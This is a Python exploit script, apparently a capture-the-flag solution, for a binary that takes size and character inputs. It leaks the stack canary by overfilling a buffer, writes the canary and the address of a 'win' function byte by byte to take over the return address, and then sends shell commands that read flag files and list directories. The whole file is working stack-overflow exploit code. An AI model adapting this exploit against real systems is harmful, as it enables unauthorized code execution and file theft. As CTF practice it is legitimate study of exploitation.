import os, sys, select, time
buf = b""
def rd(n=4096):
    return os.read(0, n)
def until(tok):
    global buf
    while tok not in buf:
        d = rd()
        if not d:
            raise EOFError
        buf += d
    i = buf.index(tok) + len(tok)
    r, buf = buf[:i], buf[i:]
    return r
def w(b):
    while b:
        n = os.write(1, b); b = b[n:]
def wr(n, c):
    until(b"size > ")
    w(b"%d\n" % n)
    until(b"char > ")
    w(bytes([c]))
    return None
def log(s): os.write(2, s.encode() + b"\n")

wr(105, 0x41)
r = until(b"size > ")
# r = A*105 + canary[1:] + \n + "size > "
body = r[:-len(b"\nsize > ")]
assert body.startswith(b"A" * 105), body
leak = body[105:]
canary = b"\x00" + leak[:7]
canary = canary.ljust(8, b"\x00")
log("canary leak %r" % canary)
# 'size > ' prompt already consumed; push back so wr works
buf = b"size > " + buf
win = 0x4011f6
for i in range(127, 119, -1):
    wr(i + 1, (win >> (8 * (i - 120))) & 0xff if i - 120 < 8 else 0)
wr(120, 0x42)
for i in range(111, 103, -1):
    wr(i + 1, canary[i - 104])
until(b"size > ")
w(b"0\n")
time.sleep(0.5)
w(b"echo MARK; cat /flag* /flag/* /home/*/flag* /app/flag* ./flag* 2>/dev/null; ls / . 2>&1; id\n")
out = b""
end = time.time() + 5
while time.time() < end:
    r, _, _ = select.select([0], [], [], 0.5)
    if r:
        d = rd()
        if not d: break
        out += d
        if out.count(b"uid=") and b"MARK" in out: break
log("RESULT:" + out.decode("latin1").split("MARK", 1)[-1].strip().replace("\n", " | "))
